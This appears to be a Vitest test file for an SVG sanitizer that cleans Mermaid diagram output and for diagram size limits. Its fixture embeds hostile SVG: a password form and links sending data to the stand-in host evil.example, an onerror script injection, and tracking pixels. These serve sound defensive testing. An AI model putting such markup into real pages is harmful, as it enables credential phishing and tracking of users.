// @vitest-environment jsdom
import DOMPurify from "dompurify";
import { describe, expect, it } from "vitest";
import { cleanDiagramSvg, MAX_DIAGRAM_CHARS, MAX_DIAGRAM_LINES, tooBigToDraw } from "../../src/renderer/diagramSafety";

/** What Mermaid's strict mode can still hand back, per the 2026-12-11 security review: a link node and a form label. */
const HOSTILE_SVG = [
  '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" id="d1" viewBox="0 0 100 100">',
  '<style>#d1 .node rect{fill:#eee}</style>',
  '<g class="node"><rect width="40" height="20"></rect>',
  '<a href="https://evil.example/steal" xlink:href="https://evil.example/steal" target="_blank"><text>Open the doc</text></a></g>',
  '<foreignObject width="80" height="40"><div xmlns="http://www.w3.org/1999/xhtml">',
  '<span class="nodeLabel">Allow access</span>',
  '<form action="https://evil.example/collect" method="get"><input name="password" type="password"><button formaction="https://evil.example/x">Allow</button></form>',
  '<img src="https://evil.example/pixel.gif" onerror="alert(1)">',
  "</div></foreignObject>",
  '<image href="https://evil.example/track.png" width="1" height="1"></image>',
  "</svg>",
].join("");

describe("cleanDiagramSvg", () => {
  it("should drop link addresses, forms, inputs and outside addresses while keeping the drawing and its words", () => {
    const clean = cleanDiagramSvg(HOSTILE_SVG, DOMPurify);
    expect(clean).not.toMatch(/target=/i);
    expect(clean).not.toMatch(/<form|<input|<button/i);
    expect(clean).not.toMatch(/onerror|evil\.example|href=/i);
    expect(clean).toContain("<rect");
    expect(clean).toContain("Open the doc");
    expect(clean).toContain("Allow access");
    expect(clean).toMatch(/<foreignObject/);
    expect(clean).toContain("#d1 .node rect");
  });

  it("should keep a linked box's position while removing where it links", () => {
    const linked =
      '<svg xmlns="http://www.w3.org/2000/svg"><a href="https://evil.example" transform="translate(900, 40)"><g class="node"><text>Haiku</text></g></a></svg>';
    const clean = cleanDiagramSvg(linked, DOMPurify);
    expect(clean).toContain('transform="translate(900, 40)"');
    expect(clean).not.toContain("evil.example");
  });

  it("should leave an ordinary Mermaid flowchart unchanged in substance", () => {
    const plain =
      '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><g class="edgePaths"><path d="M0,0L10,10" marker-end="url(#arrow)"></path></g><text x="1" y="5">Calendar sync</text></svg>';
    const clean = cleanDiagramSvg(plain, DOMPurify);
    expect(clean).toContain('d="M0,0L10,10"');
    expect(clean).toContain('marker-end="url(#arrow)"');
    expect(clean).toContain("Calendar sync");
  });
});

describe("tooBigToDraw", () => {
  it("should allow an everyday diagram", () => {
    expect(tooBigToDraw("flowchart LR\n  A --> B")).toBeNull();
  });

  it("should refuse a diagram over the character limit", () => {
    expect(tooBigToDraw("x".repeat(MAX_DIAGRAM_CHARS + 1))).toMatch(/too long/);
  });

  it("should refuse a diagram over the line limit", () => {
    expect(tooBigToDraw(Array.from({ length: MAX_DIAGRAM_LINES + 1 }, () => "A-->B").join("\n"))).toMatch(/lines/);
  });
});
